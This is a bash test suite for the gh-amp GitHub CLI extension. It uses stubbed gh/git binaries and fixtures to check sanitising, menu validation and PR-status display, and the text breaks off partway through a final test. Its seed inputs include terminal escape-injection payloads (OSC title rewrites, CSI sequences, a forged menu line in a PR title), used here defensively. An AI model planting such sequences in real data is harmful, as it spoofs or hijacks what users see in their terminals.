#!/usr/bin/env bash
# Test suite for gh-amp helper functions (the bash analogue of gh-observer's
# Go fuzz targets, PR fini-net/gh-observer#450).
#
# Sources the gh-amp script (whose main() is guarded to run only when
# executed, not sourced) and exercises the functions that parse or render
# untrusted input:
#
#   - sanitize()               -- escape/control-byte stripping
#   - valid_menu_choice()      -- interactive menu selection validation
#   - resolve_owner_repo()     -- OWNER/REPO slug parsing for GraphQL
#   - lookup_check_status()    -- checks-map key lookup
#   - color_for_status()       -- status -> color mapping
#   - draft_marker()           -- isDraft -> "(draft)" title suffix
#   - number_color()           -- isDraft -> grey/green number color
#   - classify_check_buckets() -- checks bucket JSON -> failing|pending|passing
#   - refine_checks_status()   -- two-lens checks refinement, gh stubbed (issue #51)
#   - bot_name(), parse_update_title(), normalize_diff(), update_key(),
#     is_lockfile()            -- gh amp auto's "same update" matching (issue #74)
#   - the batch PR-number filter (via the regexp it uses)
#
# and, through the scripted gh/git stub harness (make_stub_dir / drive),
# the gh-backed and interactive code: pr_list_args(), fetch_prs_json(),
# checks_status(), batch_checks_status(), cmd_list(), cmd_status(),
# select_pr(), review_pr() (every menu action), cmd_review(), cmd_auto()
# (every skip reason, dry run, scope guards), and main().
#
# Each section runs a seed corpus of known-good, known-bad, and adversarial
# inputs (the same shapes that found the fixed bugs: OSC injection, literal
# "\033" text re-interpreted by echo -e, 64-bit integer wrap in menu
# choices, and non-slug path segments spliced into GraphQL). Deeper
# randomized exploration is opt-in via `just fuzz`.
set -euo pipefail

readonly T_RED='\033[0;31m'
readonly T_GREEN='\033[0;32m'
readonly T_BLUE='\033[0;34m'
readonly T_NORMAL='\033[0m'

REPO_ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
readonly REPO_ROOT
readonly AMP="$REPO_ROOT/gh-amp"

passed=0
failed=0

# shellcheck disable=SC1090  # dynamic path computed above
source "$AMP"

assert_eq() {
    local label="$1" expected="$2" actual="$3"
    if [[ "$expected" != "$actual" ]]; then
        echo "    ${T_RED}assertion failed:${T_NORMAL} $label"
        echo "      expected: $(printf '%q' "$expected")"
        echo "      actual:   $(printf '%q' "$actual")"
        return 1
    fi
    return 0
}

assert_match() {
    local label="$1" pattern="$2" actual="$3"
    if ! grep -qE -- "$pattern" <<<"$actual"; then
        echo "    ${T_RED}assertion failed:${T_NORMAL} $label"
        echo "      expected match: /$pattern/"
        echo "      actual:   $(printf '%q' "$actual")"
        return 1
    fi
    return 0
}

# assert_no_control_bytes fails when $1 contains any control byte: the C0
# range (0x00-0x1f) plus DEL (0x7f). od -c output pattern-matches specific
# escape spellings and silently passes others (e.g. BEL, \f, \v), so this
# inspects the decimal byte dump instead. od pads short rows with leading
# spaces, so squeeze whitespace before awk: empty fields would otherwise
# coerce to 0 in the numeric comparison and defeat the check. Literal
# backslash text (bytes 5c 6e for "\n") is unaffected -- that is inert
# display text, exactly what sanitize() is supposed to leave behind.
# od -v is required: without it od collapses repeated rows (long runs of
# padding spaces, as in cmd_list's table) into a "*" line, and awk's
# string comparison "*" < 32 then reports a phantom control byte.
assert_not_match() {
    local label="$1" pattern="$2" actual="$3"
    if grep -qE -- "$pattern" <<<"$actual"; then
        echo "    ${T_RED}assertion failed:${T_NORMAL} $label"
        echo "      unexpected match: /$pattern/"
        return 1
    fi
    return 0
}

assert_no_control_bytes() {
    local label="$1" s="$2"
    local bad
    bad="$(printf '%s' "$s" | od -v -An -tu1 | tr -s ' \t' '\n' | awk 'NF && ($1 < 32 || $1 == 127) {print $1; exit}')"
    if [[ -n "$bad" ]]; then
        echo "    ${T_RED}assertion failed:${T_NORMAL} $label: control byte(s) survive (first: $bad):"
        printf '%s' "$s" | od -An -c | sed 's/^/      /'
        return 1
    fi
    return 0
}

record() {
    local label="$1" ok="$2"
    if [[ "$ok" == true ]]; then
        echo -e "  ${T_GREEN}✓${T_NORMAL} $label"
        (( passed += 1 ))
    else
        echo -e "  ${T_RED}✗${T_NORMAL} $label"
        (( failed += 1 ))
    fi
    return 0
}

# ---------------------------------------------------------------------------
# Scripted gh/git stub harness
#
# The interactive flows (select_pr, review_pr, main) and the gh-backed
# helpers only reach the outside world through three channels: the gh CLI,
# git (pull_pr), and stdin `read` for the menus. Faking all three lets the
# suite drive those flows end to end and assert *which* commands they issue
# -- merge flags, --repo propagation, draft guards -- not just that they ran.
#
# make_stub_dir builds, under $STUB_DIR:
#   bin/   gh + git stubs and a jq symlink; the stub PATH is
#          bin:/usr/bin:/bin, deliberately hermetic so a real gh, git, or
#          gh-observer elsewhere on the developer's PATH (e.g. Homebrew)
#          cannot leak into the results
#   nojq/  gh stub only, for check_dependencies' missing-jq path
#   obs/   a gh-observer binary stub, prepended to PATH when wanted
#   fx/    JSON fixtures
#
# Every stub invocation is logged as one line ("gh <args>", "git <args>",
# "gh-observer <args>") to $STUB_LOG. The gh stub serves canned answers
# picked by env vars (unset means "exit 1, empty stdout", the shape gh
# itself has for fetch failures):
#   pr list                PR_LIST_FILE
#   pr view --json         PR_VIEW_FILE           (pr view --web exits 0)
#   pr checks --json       REQUIRED_FILE when --required, else ROLLUP_FILE
#   pr review/merge/ready  exit GH_FAIL_REVIEW / GH_FAIL_MERGE / GH_FAIL_READY
#   api .../reviews        exit GH_FAIL_REVIEW (the commit-pinned approve)
#   api user               API_USER (a login, i.e. post --jq)
#   api graphql            GRAPHQL_FILE (raw for batch queries; the post
#                          --jq scalar for checks_status's single query)
#   repo view              REPO_VIEW (owner/repo, i.e. post --jq)
#   observer --help        exit 0 only when HAVE_OBSERVER is set
# With FX_DIR set (gh amp auto), pr list/view/diff, search prs, repo list,
# and api graphql are routed by repo and PR number instead -- see
# make_auto_fixtures -- and GH_FAIL_MERGE_REPO fails merges in one repo.
# The git stub exits GIT_FAIL (default 0).
# ---------------------------------------------------------------------------

STUB_DIR=""
STUB_PATH=""
STUB_LOG_FILE=""
FX=""

# Outputs of drive(): stdout, stderr, and exit status of the driven command.
out=""
err=""
rc=0

make_stub_dir() {
    STUB_DIR="$(mktemp -d)"
    STUB_LOG_FILE="$STUB_DIR/calls.log"
    STUB_PATH="$STUB_DIR/bin:/usr/bin:/bin"
    FX="$STUB_DIR/fx"
    mkdir -p "$STUB_DIR/bin" "$STUB_DIR/nojq" "$STUB_DIR/obs" "$FX"

    # Absolute shebang to the bash running the suite: the hermetic PATH
    # would otherwise resolve /bin/bash (3.2 on macOS), and under kcov the
    # stubs inherit its BASH_ENV tracer.
    {
        printf '#!%s\n' "$BASH"
        cat <<'STUB'
printf 'gh %s\n' "$*" >>"${STUB_LOG:-/dev/null}"
serve() {
    if [[ -n "${1:-}" ]]; then
        cat "$1"
        exit 0
    fi
    exit 1
}
# Multi-repo routing (gh amp auto): with FX_DIR set, answers are looked up
# by repo and PR number, and a missing fixture means "exit 1, empty".
if [[ -n "${FX_DIR:-}" ]]; then
    serve_f() {
        [[ -f "$1" ]] && cat "$1" && exit 0
        exit 1
    }
    repo="" author="" owner="" name="" prn="" prev=""
    for a in "$@"; do
        case "$prev" in
            --repo) repo="$a" ;;
            --author) author="$a" ;;
        esac
        case "$a" in
            owner=*) owner="${a#owner=}" ;;
            name=*) name="${a#name=}" ;;
            pr=*) prn="${a#pr=}" ;;
        esac
        prev="$a"
    done
    rk="${repo//\//_}"
    case "${1:-} ${2:-}" in
        "pr list") serve_f "$FX_DIR/list-$rk.json" ;;
        "pr view") serve_f "$FX_DIR/view-$rk-$3.json" ;;
        "pr diff") serve_f "$FX_DIR/diff-$rk-$3.diff" ;;
        "pr merge")
            [[ -n "${GH_FAIL_MERGE_REPO:-}" && "$repo" == "$GH_FAIL_MERGE_REPO" ]] && exit 1
            exit 0
            ;;
        "search prs") serve_f "$FX_DIR/search-${author//\//_}.json" ;;
        "repo list") serve_f "$FX_DIR/repos-$3.txt" ;;
        "api graphql") serve_f "$FX_DIR/mss-${owner}_${name}-${prn}" ;;
    esac
fi
case "${1:-}" in
    pr)
        case "${2:-}" in
            list) serve "${PR_LIST_FILE:-}" ;;
            view)
                [[ "$*" == *--web* ]] && exit 0
                serve "${PR_VIEW_FILE:-}"
                ;;
            checks)
                if [[ "$*" == *--json* ]]; then
                    # serve always exits, so the --required case never
                    # falls through to the rollup line below.
                    [[ "$*" == *--required* ]] && serve "${REQUIRED_FILE:-}"
                    serve "${ROLLUP_FILE:-}"
                fi
                exit 0
                ;;
            review) exit "${GH_FAIL_REVIEW:-0}" ;;
            merge) exit "${GH_FAIL_MERGE:-0}" ;;
            ready) exit "${GH_FAIL_READY:-0}" ;;
            diff) exit 0 ;;
        esac
        ;;
    api)
        [[ "$*" == *"/reviews "* ]] && exit "${GH_FAIL_REVIEW:-0}"
        case "${2:-}" in
            user)
                [[ -n "${API_USER:-}" ]] || exit 1
                printf '%s\n' "$API_USER"
                exit 0
                ;;
            graphql) serve "${GRAPHQL_FILE:-}" ;;
        esac
        ;;
    repo)
        [[ -n "${REPO_VIEW:-}" ]] || exit 1
        printf '%s\n' "$REPO_VIEW"
        exit 0
        ;;
    observer)
        [[ -n "${HAVE_OBSERVER:-}" ]] && exit 0
        exit 1
        ;;
esac
exit 0
STUB
    } >"$STUB_DIR/bin/gh"

    {
        printf '#!%s\n' "$BASH"
        cat <<'STUB'
printf 'git %s\n' "$*" >>"${STUB_LOG:-/dev/null}"
exit "${GIT_FAIL:-0}"
STUB
    } >"$STUB_DIR/bin/git"

    {
        printf '#!%s\n' "$BASH"
        cat <<'STUB'
printf 'gh-observer %s\n' "$*" >>"${STUB_LOG:-/dev/null}"
STUB
    } >"$STUB_DIR/obs/gh-observer"

    chmod +x "$STUB_DIR/bin/gh" "$STUB_DIR/bin/git" "$STUB_DIR/obs/gh-observer"
    cp "$STUB_DIR/bin/gh" "$STUB_DIR/nojq/gh"
    ln -s "$(command -v jq)" "$STUB_DIR/bin/jq"

    # Fixtures. pr-plain/pr-draft are `gh pr view` answers for PR #42 by
    # alice; list-two is a `gh pr list` answer with a plain PR (#7) and a
    # draft (#9) whose title carries an OSC title-injection payload and an
    # embedded newline.
    printf '%s' '{"title":"Fix the thing","author":{"login":"alice"},"headRefName":"feat","baseRefName":"main","state":"OPEN","reviewDecision":"REVIEW_REQUIRED","mergeable":"MERGEABLE","isDraft":false,"url":"https://github.com/o/r/pull/42"}' >"$FX/pr-plain.json"
    printf '%s' '{"title":"Half done","author":{"login":"alice"},"headRefName":"wip","baseRefName":"main","state":"OPEN","reviewDecision":"REVIEW_REQUIRED","mergeable":"MERGEABLE","isDraft":true,"url":"https://github.com/o/r/pull/42"}' >"$FX/pr-draft.json"
    printf '%s' '[{"number":7,"title":"Add widgets","author":{"login":"alice"},"headRefName":"feat","baseRefName":"main","reviewDecision":"APPROVED","mergeable":"MERGEABLE","isDraft":false},{"number":9,"title":"\u001b]0;pwned\u0007Evil\nTitle","author":{"login":"mallory"},"headRefName":"wip","baseRefName":"main","reviewDecision":"CHANGES_REQUESTED","mergeable":"CONFLICTING","isDraft":true}]' >"$FX/list-two.json"
    printf '%s' '[]' >"$FX/list-empty.json"
    printf '%s' '{"data":{"repository":{"pr1":{"mergeStateStatus":"CLEAN"},"pr2":{"mergeStateStatus":"DIRTY"}}}}' >"$FX/batch-two.json"
    printf '%s' '{"data":{"repository":{"pr1":{"mergeStateStatus":"CLEAN"},"pr2":{"mergeStateStatus":"BLOCKED"},"pr3":{"mergeStateStatus":"DRAFT"},"pr4":{"mergeStateStatus":"UNKNOWN"},"pr5":{"mergeStateStatus":"WEIRD"}}}}' >"$FX/batch-five.json"
    printf '%s' '[{"bucket":"fail"}]' >"$FX/buckets-fail.json"
    printf '%s' '[]' >"$FX/buckets-empty.json"
    printf '%s' '[{"bucket":"skipping"},{"bucket":"pass"},{"bucket":"pass"},{"bucket":"pass"},{"bucket":"pass"},{"bucket":"pass"},{"bucket":"pass"},{"bucket":"pass"},{"bucket":"pass"},{"bucket":"pass"},{"bucket":"pass"},{"bucket":"fail"},{"bucket":"skipping"}]' >"$FX/rollup-409.json"
    printf '%s' '[{"bucket":"pass"},{"bucket":"skipping"}]' >"$FX/buckets-pass.json"
    printf '%s' '[{"bucket":"pass"},{"bucket":"pending"}]' >"$FX/buckets-pending.json"
}

# drive INPUT [VAR=value ...] -- COMMAND [ARGS...]
#
# Run COMMAND (usually a gh-amp function) in a subshell with the stub PATH,
# a fresh call log, the given variables exported (gh-amp globals like REPO
# or MERGE_STRATEGY included -- the subshell keeps them from leaking), and
# INPUT on stdin (one line per menu answer). Sets out (stdout), err
# (stderr), and rc. The here-string always appends a newline, so
# `drive ""` delivers one empty line, not immediate EOF; once the scripted
# lines are consumed, the next read does hit EOF. Both an empty line and EOF
# land on the "" (exit) branch of both menus today, so a forgotten
# terminator ends the flow instead of hanging the suite -- but these tests
# cannot tell the two apart if a menu ever starts to.
#
# Tests share $STUB_DIR/stderr and $STUB_DIR/mss scratch files; that is safe
# only because the suite runs sequentially.
drive() {
    local input="$1"
    shift
    local envs=()
    while [[ $# -gt 0 && "$1" != "--" ]]; do
        envs+=("$1")
        shift
    done
    shift
    : >"$STUB_LOG_FILE"
    rc=0
    out="$(
        export PATH="$STUB_PATH" STUB_LOG="$STUB_LOG_FILE"
        if (( ${#envs[@]} > 0 )); then
            export "${envs[@]}"
        fi
        "$@" <<<"$input" 2>"$STUB_DIR/stderr"
    )" || rc=$?
    err="$(cat "$STUB_DIR/stderr")"
}

assert_called() {
    local label="$1" pattern="$2"
    if ! grep -qE -- "$pattern" "$STUB_LOG_FILE"; then
        echo "    ${T_RED}assertion failed:${T_NORMAL} $label"
        echo "      no call matching /$pattern/ in:"
        sed 's/^/        /' "$STUB_LOG_FILE"
        return 1
    fi
    return 0
}

assert_not_called() {
    local label="$1" pattern="$2"
    if grep -qE -- "$pattern" "$STUB_LOG_FILE"; then
        echo "    ${T_RED}assertion failed:${T_NORMAL} $label"
        echo "      unexpected call matching /$pattern/:"
        grep -E -- "$pattern" "$STUB_LOG_FILE" | sed 's/^/        /'
        return 1
    fi
    return 0
}

assert_no_calls() {
    local label="$1"
    if [[ -s "$STUB_LOG_FILE" ]]; then
        echo "    ${T_RED}assertion failed:${T_NORMAL} $label"
        echo "      expected no stub calls, got:"
        sed 's/^/        /' "$STUB_LOG_FILE"
        return 1
    fi
    return 0
}

test_sanitize() {
    local ok=true

    # Known-good: ordinary text passes through untouched.
    assert_eq "sanitize plain" "Add fuzzy matching to gh amp" \
        "$(sanitize "Add fuzzy matching to gh amp")" || ok=false
    assert_eq "sanitize unicode" "héllo wörld → ✓" \
        "$(sanitize "héllo wörld → ✓")" || ok=false

    # SGR color codes are stripped (pre-existing behavior).
    assert_eq "sanitize sgr" "aredb" \
        "$(sanitize $'a\033[31mred\033[0mb')" || ok=false

    # Adversarial seeds: OSC title injection (found by fuzzing).
    assert_eq "sanitize osc-bel" "after" \
        "$(sanitize $'\033]0;pwned\007after')" || ok=false
    assert_eq "sanitize osc-st" "after" \
        "$(sanitize $'\033]0;x\033\\after')" || ok=false
    assert_eq "sanitize osc-only" "" \
        "$(sanitize $'\033]0;title\007')" || ok=false

    # Other CSI codes (cursor movement, erase) are stripped too -- including
    # private/intermediate-parameter forms like ESC[?25h and ESC[!p, which a
    # digits-only parameter class used to leave behind as inert "[?25h" text
    # (third review pass of #41).
    assert_eq "sanitize csi-erase" "cursor" \
        "$(sanitize $'\033[2J\033[1;5Hcursor')" || ok=false
    assert_eq "sanitize csi-private" "cursor-on" \
        "$(sanitize $'\033[?25hcursor-on')" || ok=false
    assert_eq "sanitize csi-intermediate" "reset" \
        "$(sanitize $'\033[!preset')" || ok=false

    # CR/BS rewrite attacks and interior LF (menu-line forgery).
    assert_eq "sanitize cr-bs" "xyz" \
        "$(sanitize $'x\ry\bz')" || ok=false
    assert_eq "sanitize lf" "ab" \
        "$(sanitize $'a\nb')" || ok=false

    # Stray ESC and BEL must not survive.
    assert_eq "sanitize bare-esc" "" "$(sanitize $'\033')" || ok=false
    assert_eq "sanitize bel" "bell" "$(sanitize $'\007bell')" || ok=false

    record "sanitize()" "$ok"
}

test_valid_menu_choice() {
    local ok=true

    # Valid selections.
    if ! valid_menu_choice 1 5; then
        echo "    1 of 5 rejected"; ok=false
    fi
    if ! valid_menu_choice 4 5; then
        echo "    4 of 5 rejected"; ok=false
    fi

    # Boundary rejections: 0 and count itself are not items.
    valid_menu_choice 0 5 && { echo "    0 accepted"; ok=false; }
    valid_menu_choice 5 5 && { echo "    count accepted"; ok=false; }

    # Non-numeric and empty.
    valid_menu_choice abc 5 && { echo "    abc accepted"; ok=false; }
    valid_menu_choice "" 5 && { echo "    empty accepted"; ok=false; }
    valid_menu_choice "1x" 5 && { echo "    1x accepted"; ok=false; }
    valid_menu_choice " 1" 5 && { echo "    space-padded accepted"; ok=false; }

    # Integer-overflow wrap (found by fuzzing): 2^64+3 wraps to 3 under
    # int64 arithmetic and used to select item 3. The length cap rejects it.
    valid_menu_choice 18446744073709551619 5 && { echo "    2^64+3 accepted"; ok=false; }
    valid_menu_choice 99999999999999999999 5 && { echo "    20-digit accepted"; ok=false; }

    # Leading zeros are octal hazards ("08" is a parse error, not 8).
    valid_menu_choice 08 5 && { echo "    08 accepted"; ok=false; }
    valid_menu_choice 007 5 && { echo "    007 accepted"; ok=false; }

    record "valid_menu_choice()" "$ok"
}

test_resolve_owner_repo() {
    local ok=true
    local out

    # Valid: plain owner/repo slugs.
    REPO="fini-net/gh-amp"
    out="$(resolve_owner_repo)"
    assert_eq "plain slug" "fini-net gh-amp" "$out" || ok=false

    # Valid: host-prefixed form (one leading segment is stripped).
    REPO="github.com/fini-net/gh-amp"
    out="$(resolve_owner_repo)"
    assert_eq "host-prefixed" "fini-net gh-amp" "$out" || ok=false

    # Valid: dots and underscores are legal slug characters.
    REPO="o.name/re_name-2"
    out="$(resolve_owner_repo)"
    assert_eq "dotted slug" "o.name re_name-2" "$out" || ok=false

    # Adversarial: extra path segments used to yield owner="b", name="c/d".
    REPO="a/b/c/d"
    out="$(resolve_owner_repo)"
    [[ -z "$out" ]] || { echo "    a/b/c/d accepted: $out"; ok=false; }

    # Adversarial: spaces must not parse as slugs (found by fuzzing).
    REPO="host/o wner/re po"
    out="$(resolve_owner_repo)"
    [[ -z "$out" ]] || { echo "    spaced repo accepted: $out"; ok=false; }

    # Degenerate shapes. (Empty REPO is not listed: when REPO is empty the
    # function intentionally falls back to the current repo via gh, which is
    # exercised by the live test_list/test_review recipes instead.)
    for r in "x//y" "_" "owner/" "/repo" "a/b/" "owner" "o wner/re po"; do
        REPO="$r"
        out="$(resolve_owner_repo)"
        [[ -z "$out" ]] || { echo "    [$r] accepted: $out"; ok=false; }
    done
    # shellcheck disable=SC2034  # reset for later tests
    REPO=""

    record "resolve_owner_repo()" "$ok"
}

test_lookup_check_status() {
    local ok=true
    local map="42 passing
7 failing
13 pending"

    assert_eq "found" "passing" "$(lookup_check_status 42 "$map")" || ok=false
    assert_eq "found failing" "failing" "$(lookup_check_status 7 "$map")" || ok=false
    assert_eq "missing" "" "$(lookup_check_status 99 "$map")" || ok=false
    assert_eq "empty status line" "" "$(lookup_check_status 8 "$map")" || ok=false

    # Non-numeric keys are rejected, not passed to awk.
    assert_eq "non-numeric key" "" "$(lookup_check_status "1 2" "$map")" || ok=false
    assert_eq "backslash key" "" "$(lookup_check_status '4\2' "$map")" || ok=false

    record "lookup_check_status()" "$ok"
}

test_classify_check_buckets() {
    # The bucket classifier drives the checks: refinement (issue #51), so
    # its output must be exact: fail/cancel -> failing, pending -> pending,
    # pass/skipping -> passing. No-signal shapes (empty input, empty array,
    # non-array JSON, malformed JSON, garbage elements) must print NOTHING:
    # an empty result is the caller's cue to degrade, so a stray "passing"
    # here would be exactly the misleading green light issue #21 guards
    # against. Mixed valid+garbage shapes (e.g. a fail bucket followed by
    # a number) are deliberately excluded: jq's any/2 short-circuits on
    # modern jq but errors on jq 1.6-era builds, so their output is
    # jq-version-dependent rather than a stable classifier contract.
    local ok=true
    local out

    out="$(printf '%s' '[{"bucket":"fail"}]' | classify_check_buckets)"
    assert_eq "fail -> failing" "failing" "$out" || ok=false
    out="$(printf '%s' '[{"bucket":"cancel"}]' | classify_check_buckets)"
    assert_eq "cancel -> failing" "failing" "$out" || ok=false
    out="$(printf '%s' '[{"bucket":"pending"}]' | classify_check_buckets)"
    assert_eq "pending -> pending" "pending" "$out" || ok=false
    out="$(printf '%s' '[{"bucket":"pass"}]' | classify_check_buckets)"
    assert_eq "pass -> passing" "passing" "$out" || ok=false
    out="$(printf '%s' '[{"bucket":"skipping"},{"bucket":"skipping"}]' | classify_check_buckets)"
    assert_eq "skipping-only -> passing" "passing" "$out" || ok=false

    # Precedence: a red X outranks yellow, yellow outranks green.
    out="$(printf '%s' '[{"bucket":"pass"},{"bucket":"fail"},{"bucket":"pending"}]' | classify_check_buckets)"
    assert_eq "fail beats pending" "failing" "$out" || ok=false
    out="$(printf '%s' '[{"bucket":"pass"},{"bucket":"pending"}]' | classify_check_buckets)"
    assert_eq "pending beats pass" "pending" "$out" || ok=false

    # The issue #51 seed: the full rollup of www-chicks-net PR #409 (a
    # failing actionlint among passing/skipping checks) must surface the
    # failure, not hide it behind "pending".
    out="$(printf '%s' '[{"bucket":"skipping"},{"bucket":"pass"},{"bucket":"pass"},{"bucket":"pass"},{"bucket":"pass"},{"bucket":"pass"},{"bucket":"pass"},{"bucket":"pass"},{"bucket":"pass"},{"bucket":"pass"},{"bucket":"pass"},{"bucket":"fail"},{"bucket":"skipping"}]' | classify_check_buckets)"
    assert_eq "PR #409 rollup -> failing" "failing" "$out" || ok=false

    # No-signal shapes print nothing (degradation cue, never "passing").
    local shape
    for shape in '[]' '' 'not json' 'null' '{"bucket":"fail"}' '[1,2]'; do
        out="$(printf '%s' "$shape" | classify_check_buckets)"
        if [[ -n "$out" ]]; then
            echo "    [$shape] produced: $(printf '%q' "$out")"
            ok=false
        fi
    done

    record "classify_check_buckets()" "$ok"
}

test_refine_checks_status_fallback() {
    # End-to-end regression for issue #51 with gh stubbed on PATH: when the
    # required-check lens exits 1 with empty stdout -- the real behavior
    # for "no required checks reported on the ... branch" on unprotected
    # repos, and indistinguishable there from a genuine fetch failure --
    # refine_checks_status must fall back to the full-rollup lens instead
    # of printing a "pending" that can never resolve. Also pins the issue
    # #21 guard: when BOTH lenses degrade, the answer is "pending", never
    # "passing". The stub mirrors verified gh behavior: `--json` mode exits
    # 0 with data even when checks fail, while "no required checks" and
    # fetch failures exit 1 with empty stdout (message on stderr).
    # The shared stub serves --required invocations from REQUIRED_FILE and
    # rollup invocations from ROLLUP_FILE, exiting 1 with empty stdout when
    # unset (the no-required-checks / fetch-failure shape). Fixtures: the
    # required lens failing / empty, and rollups matching the live PR #409
    # data (one failing check), all-pass, and pending.
    local ok=true

    # Issue #51: required lens degrades (no branch protection), rollup
    # shows PR #409's failing actionlint -> failing, not a "pending" that
    # can never resolve.
    drive "" ROLLUP_FILE="$FX/rollup-409.json" -- refine_checks_status 409
    assert_eq "no required checks + failing rollup -> failing" "failing" "$out" || ok=false
    assert_called "required lens asked first" '^gh pr checks 409 --required --json bucket$' || ok=false
    assert_called "rollup lens asked second" '^gh pr checks 409 --json bucket$' || ok=false

    # Issue #21 guard: both lenses degrade -> pending, never passing.
    drive "" -- refine_checks_status 409
    assert_eq "both lenses degrade -> pending" "pending" "$out" || ok=false

    # Required lens degrades, rollup all green -> passing (the checks
    # genuinely pass; the merge blocker shows in other columns).
    drive "" ROLLUP_FILE="$FX/buckets-pass.json" -- refine_checks_status 409
    assert_eq "no required checks + passing rollup -> passing" "passing" "$out" || ok=false

    # Required lens degrades, rollup has a pending bucket -> pending
    # (truthful this time: something is actually still running).
    drive "" ROLLUP_FILE="$FX/buckets-pending.json" -- refine_checks_status 409
    assert_eq "no required checks + pending rollup -> pending" "pending" "$out" || ok=false

    # The required lens still wins when it has data: no fallback to the
    # (greener) rollup lens.
    drive "" REQUIRED_FILE="$FX/buckets-fail.json" ROLLUP_FILE="$FX/buckets-pass.json" -- refine_checks_status 409
    assert_eq "required lens data wins over rollup" "failing" "$out" || ok=false
    assert_not_called "no rollup fetch when required lens answers" '^gh pr checks 409 --json bucket$' || ok=false

    # A required lens that fetches an empty array falls through to the
    # rollup too -- the old empty->passing branch was dead code and is
    # gone (issue #51); "passing" here would be a green light with no
    # data behind it.
    drive "" REQUIRED_FILE="$FX/buckets-empty.json" ROLLUP_FILE="$FX/rollup-409.json" -- refine_checks_status 409
    assert_eq "empty required array + failing rollup -> failing" "failing" "$out" || ok=false

    # --repo rides along on both lenses.
    drive "" REPO=o/r -- refine_checks_status 409
    assert_called "required lens carries --repo" '^gh pr checks 409 --repo o/r --required' || ok=false
    assert_called "rollup lens carries --repo" '^gh pr checks 409 --repo o/r --json' || ok=false

    record "refine_checks_status() two-lens fallback" "$ok"
}

test_batch_pr_number_filter() {
    # The filter regex used by batch_checks_status before splicing numbers
    # into a GraphQL query string. Kept in sync with the script; the fuzz
    # suite exercises it through generated numbers.
    local ok=true
    local re='^[1-9][0-9]{0,9}$'

    for n in 1 7 42 12345 999999999 1234567890; do
        [[ "$n" =~ $re ]] || { echo "    $n rejected"; ok=false; }
    done
    for n in 0 007 08 18446744073709551619 99999999999999999999 "42x" "x42" "4 2" "4.2" "-42" "" "4\\2"; do
        [[ "$n" =~ $re ]] && { echo "    $n accepted"; ok=false; }
    done

    record "batch PR-number filter" "$ok"
}

test_color_for_status() {
    local ok=true

    assert_match "passing->green" $'\033\[32m' "$(color_for_status passing)" || ok=false
    assert_match "pending->yellow" $'\033\[33m' "$(color_for_status pending)" || ok=false
    assert_match "failing->red" $'\033\[31m' "$(color_for_status failing)" || ok=false
    assert_match "unknown->reset" $'\033\[0m' "$(color_for_status bogus)" || ok=false

    record "color_for_status()" "$ok"
}

test_draft_marker() {
    # The isDraft signal drives the "(draft)" title suffix and the
    # review-flow draft guards, so only jq's exact boolean "true" may
    # render the marker. Everything else -- other casings, numerics,
    # truthy spellings, junk, null (jq's rendering of a missing field),
    # and escape soup -- must render as empty output so malformed data
    # can never forge a draft marker on a non-draft PR (issue #49).
    local ok=true

    local marker
    marker="$(draft_marker true)"
    assert_match "true renders marker" '\(draft\)' "$marker" || ok=false
    assert_match "true renders dim color" $'\033\[2m' "$marker" || ok=false
    assert_match "true resets color" $'\033\[0m' "$marker" || ok=false

    local v out
    for v in false null True TRUE 1 0 yes "" " " "true " " true" "truefalse" $'\033[31mtrue' "true\033[31m"; do
        out="$(draft_marker "$v")"
        if [[ -n "$out" ]]; then
            echo "    [$v] rendered a marker: $(printf '%q' "$out")"
            ok=false
        fi
    done

    record "draft_marker()" "$ok"
}

test_number_color() {
    # Draft PR numbers render in grey (bright black, SGR 90 -- the same
    # code `gh pr list` uses); everything else stays green (issue #52).
    # Only jq's exact boolean "true" may pick grey: other casings,
    # numerics, truthy spellings, junk, null (jq's rendering of a
    # missing field), and escape soup must all stay green so malformed
    # data can never grey out a non-draft PR's number. The corpus is the
    # same one that must not render a draft marker (test_draft_marker):
    # the two helpers share the exact-true predicate.
    local ok=true

    assert_match "true->grey" $'\033\[90m' "$(number_color true)" || ok=false

    local v out
    for v in false null True TRUE 1 0 yes "" " " "true " " true" "truefalse" $'\033[31mtrue' "true\033[31m"; do
        out="$(number_color "$v")"
        assert_match "[$v]->green" $'\033\[32m' "$out" || ok=false
    done

    record "number_color()" "$ok"
}

test_display_inert() {
    # The display fix: untrusted titles must render as inert text. Reproduce
    # the select_pr/review_pr printf pattern and assert no escape bytes are
    # emitted and no extra lines are forged.
    local ok=true
    local title='\033[31mEVIL\n99) Exit'

    local sanitized out
    sanitized="$(sanitize "$title")"
    out="$(printf '%s' "  1)  #7  "; printf '%s\n' "$sanitized")"

    # Literal backslash text survives (the user sees the raw characters)...
    assert_match "literal text preserved" '\\033\[31mEVIL' "$out" || ok=false
    # ...but emits no real escape bytes and forges no second line.
    assert_no_control_bytes "no escape bytes in rendered title" "$out" || ok=false
    [[ "$(printf '%s\n' "$out" | wc -l)" -eq 1 ]] || {
        echo "    rendered title spans multiple lines"; ok=false
    }

    record "display renders untrusted titles inertly" "$ok"
}

test_log_streams() {
    # Stream contract for the log helpers (second review pass of #41): each
    # helper must write its icon AND message to one stream. A split (icon on
    # stdout, message on stderr) leaks a bare colored icon into consumers
    # capturing only stdout and loses the icon for stderr-only consumers.
    # log_info/log_success: stdout. log_warn/log_error: stderr (matches the
    # Unix convention and the original log_error behavior).
    local ok=true
    local out err

    out="$(log_info "info message" 2>/dev/null)"
    assert_match "log_info icon on stdout" 'ℹ' "$out" || ok=false
    assert_match "log_info message on stdout" 'info message' "$out" || ok=false
    out="$(log_success "success message" 2>/dev/null)"
    assert_match "log_success icon on stdout" '✓' "$out" || ok=false
    assert_match "log_success message on stdout" 'success message' "$out" || ok=false

    out="$(log_warn "warn message" 2>/dev/null)"
    if [[ -n "$out" ]]; then
        echo "    log_warn leaked to stdout: $(printf '%q' "$out")"
        ok=false
    fi
    err="$(log_warn "warn message" 2>&1 >/dev/null)"
    assert_match "log_warn icon on stderr" '⚠' "$err" || ok=false
    assert_match "log_warn message on stderr" 'warn message' "$err" || ok=false

    out="$(log_error "error message" 2>/dev/null)"
    if [[ -n "$out" ]]; then
        echo "    log_error leaked to stdout: $(printf '%q' "$out")"
        ok=false
    fi
    err="$(log_error "error message" 2>&1 >/dev/null)"
    assert_match "log_error icon on stderr" '✗' "$err" || ok=false
    assert_match "log_error message on stderr" 'error message' "$err" || ok=false

    record "log helpers keep icon+message on one stream" "$ok"
}

test_sourceable() {
    # main() must not run when the script is sourced. Two checks:
    #
    # 1. Functional probe (the real regression test): source the script
    #    with arguments in a fresh bash. With the BASH_SOURCE guard intact,
